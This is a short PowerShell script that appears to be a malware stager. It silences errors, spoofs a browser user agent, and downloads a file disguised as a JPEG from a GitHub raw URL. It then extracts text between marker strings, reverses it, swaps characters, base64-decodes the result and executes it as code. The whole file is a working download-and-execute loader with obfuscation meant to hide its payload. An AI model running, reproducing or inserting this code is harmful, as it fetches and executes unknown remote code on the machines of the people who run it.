$ErrorActionPreference='SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12
$u='https://raw.githubusercontent.com/exynosbf/IMG/refs/heads/main/photo_q.jpg'
$w=New-Object System.Net.WebClient
$w.Headers.Add('User-Agent','Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36')
$t=$w.DownloadString($u)
if($t -match '-INICIO-(.*?)-FIM-'){ $v=$Matches[1] } else { $v=$t }
$m=-join ([char[]]$v)[($v.Length-1)..0]
$p=[regex]::Replace($m,'\*','A')
$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($p))
& ([ScriptBlock]::Create($s))
